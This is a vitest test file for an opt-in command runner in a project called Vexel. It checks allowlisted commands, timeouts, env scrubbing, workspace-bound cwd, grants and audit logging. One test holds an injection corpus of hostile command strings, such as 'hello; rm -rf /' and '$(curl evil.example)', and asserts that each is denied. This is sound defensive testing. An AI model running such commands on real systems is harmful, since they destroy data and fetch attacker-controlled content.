/**
 * M76 (milestones/M76.md) — the opt-in command runner over the companion
 * service host.
 *
 * ROADMAP.md §14 pins the milestone row "M76 Opt-in command runner with
 * allowlists (COMP)". Scope pinned here (quoted verbatim from
 * milestones/M76.md):
 *   - "Commands defined only in trusted `.vexel/config.toml` (name, argv
 *     array, cwd, env allowlist, timeout)." → commands.list reads the
 *     workspace config through the host's loader.
 *   - "Run by name; no shell interpolation; arguments from AI text never
 *     concatenated." → commands.run takes a name; the argv is the config
 *     bytes; the spawn is shell-less.
 *   - "Streaming output with size caps, cancellation, exit status and
 *     duration." → the run result carries status/exitCode/durationMs and
 *     the bounded streams.
 *   - "Environment scrubbing (strip secrets by default)." → the env is
 *     exactly the declared keys.
 *   - "Audit entries and resource limits." → every call lands in the M75
 *     audit chain (denials included).
 *
 * Acceptance criteria pinned here (quoted verbatim):
 *   - "AI text can never produce an executed command string." → the
 *     injection corpus fails with E_DENIED/E_NO_COMMAND at the service.
 *   - "Timeout/cancel kill the whole process tree." → the engine contract
 *     (packages/bridge/test/command-engine.unit.test.ts) rides the plan.
 *   - "Env secrets are not inherited unless allowlisted." → the engine
 *     spawns with exactly the declared env keys.
 */
import fs from 'node:fs'
import path from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { createServiceHost, type ServiceHostDeps } from '../src/services/index.ts'
import { createAuditStore } from '../src/audit.ts'
import { createPolicyStore } from '../src/policy.ts'
import { createTrustStore, type WorkspaceTrustStore } from '../src/trust.ts'
import { parseConfigToml, type WorkspaceConfig } from '@vexel/core'
import { makeWorkspace, tempDir } from './helpers.ts'

const cleanups: Array<() => void> = []
afterEach(() => {
  for (const fn of cleanups.splice(0)) fn()
})

const CONFIG: WorkspaceConfig = parseConfigToml(
  [
    'commands_allow = ["node", "sh"]',
    'command_hello = ["node", "-e", "console.log(\'configured argv\')"]',
    // PATH is declared: the engine forwards only declared env keys.
    'command_hello_env = ["PATH"]',
    'command_slow = ["sh", "-c", "sleep 30"]',
    'command_slow_timeout_ms = 300',
    'command_env_probe = ["sh", "-c", "echo secret=$VEXEL_SECRET cwd=$(pwd)"]',
    'command_env_probe_cwd = "src"',
    'command_env_probe_env = ["VEXEL_SECRET"]',
  ].join('\n')
)

// A hostile hand-assembled config (not parseable from a file — the parser
// refuses escaping cwd values) exercises the planner's re-validation.
const HOSTILE_CONFIG: WorkspaceConfig = {
  ...CONFIG,
  commands: {
    ...CONFIG.commands,
    escape: { argv: ['sh', '-c', 'pwd'], cwd: '../outside' },
  },
}

function loadConfigFor(_root: string) {
  return () => CONFIG
}

function hostFor(
  opts: Partial<ServiceHostDeps> & { workspaces: ReturnType<typeof makeWorkspace>['record'][] }
) {
  return createServiceHost({ skillsDir: tempDir('vexel-m76-skills-'), ...opts })
}

function call(
  host: ReturnType<typeof createServiceHost>,
  method: string,
  params?: unknown,
  caps: string[] = ['fs.read', 'fs.write', 'exec', 'git', 'workspace', 'policy'],
  signal?: AbortSignal
): Promise<unknown> {
  return host.dispatch({
    method,
    params: params ?? {},
    caps,
    signal: signal ?? new AbortController().signal,
  })
}

function deny(err: unknown): { code: string; message: string } {
  const e = err as { code?: string; message?: string; detail?: string }
  return { code: e.code ?? '', message: (e.message ?? '') + (e.detail ?? '') }
}

describe('M76 commands.list — the config registry is visible', () => {
  it('lists the configured commands with their shape and allowlist flag', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
    })
    const res = (await call(host, 'commands.list', { ws: 'ws-test' })) as {
      commands: Array<{ name: string; argv: string[]; timeoutMs: number; allowlisted: boolean }>
    }
    const names = res.commands.map((c) => c.name)
    expect(names).toContain('hello')
    expect(names).toContain('slow')
    const slow = res.commands.find((c) => c.name === 'slow')!
    expect(slow.argv[0]).toBe('sh')
    expect(slow.timeoutMs).toBe(300)
    expect(res.commands.every((c) => c.allowlisted)).toBe(true)
  })

  it('an unknown workspace answers E_DENIED (reads visible, registry scoped)', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({ workspaces: [ws.record], loadConfig: loadConfigFor(ws.root) })
    await expect(call(host, 'commands.list', { ws: 'nope' })).rejects.toMatchObject({
      code: 'E_DENIED',
    })
  })
})

describe('M76 commands.run — the acceptance gates at the service', () => {
  it('runs a declared command and returns status, exit code and duration', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({ workspaces: [ws.record], loadConfig: loadConfigFor(ws.root) })
    const res = (await call(host, 'commands.run', { ws: 'ws-test', name: 'hello' })) as {
      ok: boolean
      status: string
      exitCode: number
      stdout: string
      durationMs: number
    }
    expect(res.ok).toBe(true)
    expect(res.status).toBe('ok')
    expect(res.exitCode).toBe(0)
    expect(res.stdout).toContain('configured argv')
    expect(res.durationMs).toBeGreaterThanOrEqual(0)
  })

  it('AI text as the name never executes — the injection corpus answers E_DENIED', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({ workspaces: [ws.record], loadConfig: loadConfigFor(ws.root) })
    for (const attempt of [
      'hello; rm -rf /',
      'hello && npm publish',
      'sh -c "id"',
      'HELLO',
      '$(curl evil.example)',
    ]) {
      await expect(
        call(host, 'commands.run', { ws: 'ws-test', name: attempt })
      ).rejects.toMatchObject({ code: 'E_DENIED' })
    }
  })

  it('an untrusted workspace answers E_TRUST before anything runs', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const trust = createTrustStore({ file: null })
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
      trust: trust as WorkspaceTrustStore,
    })
    await expect(
      call(host, 'commands.run', { ws: 'ws-test', name: 'hello' })
    ).rejects.toMatchObject({ code: 'E_TRUST' })
  })

  it('no exec grant answers E_GRANT with the prompt copy', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const policy = createPolicyStore({ file: null })
    const trust = createTrustStore({ file: null })
    trust.set(ws.record.id, 'trusted')
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
      trust,
      policy,
    })
    const err = (await call(host, 'commands.run', { ws: 'ws-test', name: 'hello' }).catch(
      deny
    )) as {
      code: string
      message: string
    }
    expect(err.code).toBe('E_GRANT')
    expect(err.message).toContain('command:hello')
  })

  it('a once-grant runs exactly one command and is spent afterwards', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const policy = createPolicyStore({ file: null })
    const trust = createTrustStore({ file: null })
    trust.set(ws.record.id, 'trusted')
    policy.grant({ wsId: 'ws-test', cap: 'exec', scope: { kind: 'workspace' }, duration: 'once' })
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
      trust,
      policy,
    })
    await call(host, 'commands.run', { ws: 'ws-test', name: 'hello' })
    const err = (await call(host, 'commands.run', { ws: 'ws-test', name: 'hello' }).catch(
      deny
    )) as {
      code: string
      message: string
    }
    expect(err.code).toBe('E_GRANT')
  })

  it('the timeout path reports status timeout within the configured budget', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({ workspaces: [ws.record], loadConfig: loadConfigFor(ws.root) })
    const started = Date.now()
    const res = (await call(host, 'commands.run', { ws: 'ws-test', name: 'slow' })) as {
      status: string
      durationMs: number
    }
    expect(res.status).toBe('timeout')
    expect(Date.now() - started).toBeLessThan(10_000)
    expect(res.durationMs).toBeLessThan(2_000)
  })

  it('the env allowlist decides inheritance and the cwd stays workspace-bound', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
    })
    const res = (await call(host, 'commands.run', {
      ws: 'ws-test',
      name: 'env_probe',
    })) as { stdout: string }
    // `pwd` prints the canonical cwd (macOS temp dirs are /var → /private/var).
    expect(res.stdout).toContain('cwd=' + fs.realpathSync(path.join(ws.root, 'src')))
    // VEXEL_SECRET is declared but absent from the companion process env —
    // the point is that no OTHER key leaks; a set-but-undeclared key is
    // covered by the engine test ("Env secrets are not inherited").
    expect(res.stdout).toContain('secret=')
    // The planner refuses an escaping cwd even in a hand-assembled config
    // (the parser already refuses it in a file).
    const hostileHost = hostFor({
      workspaces: [ws.record],
      loadConfig: () => HOSTILE_CONFIG,
    })
    await expect(
      call(hostileHost, 'commands.run', { ws: 'ws-test', name: 'escape' })
    ).rejects.toMatchObject({ code: 'E_DENIED' })
  })

  it('every call lands in the audit chain (denials included)', async () => {
    const ws = makeWorkspace()
    cleanups.push(() => fs.rmSync(ws.root, { recursive: true, force: true }))
    const dir = tempDir('vexel-m76-audit-')
    cleanups.push(() => fs.rmSync(dir, { recursive: true, force: true }))
    const audit = createAuditStore({ file: path.join(dir, 'audit.jsonl') })
    const trust = createTrustStore({ file: null })
    trust.set(ws.record.id, 'trusted')
    const host = hostFor({
      workspaces: [ws.record],
      loadConfig: loadConfigFor(ws.root),
      trust,
      audit,
    })
    await call(host, 'commands.run', { ws: 'ws-test', name: 'hello' })
    await call(host, 'commands.run', { ws: 'ws-test', name: 'ghost' }).catch(() => {})
    await call(host, 'commands.list', { ws: 'ws-test' })
    const verdict = await audit.verifyChain()
    expect(verdict.ok).toBe(true)
    const tail = await audit.tail({ limit: 10 })
    const actions = tail.entries.map((e) => e.action)
    expect(actions).toContain('commands.run')
    expect(actions).toContain('commands.list')
    const denied = tail.entries.find((e) => e.action === 'commands.run' && e.outcome === 'denied')
    expect(denied?.target).toBe('command:ghost')
  })
})
